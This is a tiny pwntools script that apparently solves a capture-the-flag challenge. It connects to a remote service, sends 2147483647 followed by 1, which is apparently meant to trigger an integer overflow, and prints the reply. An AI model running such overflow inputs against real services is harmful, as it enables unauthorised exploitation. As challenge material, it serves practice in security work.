from pwn import *

p = remote('rivit.dev', 11009)

p.sendline(b'2147483647')
p.sendline(b'1')

print(p.clean(1.0))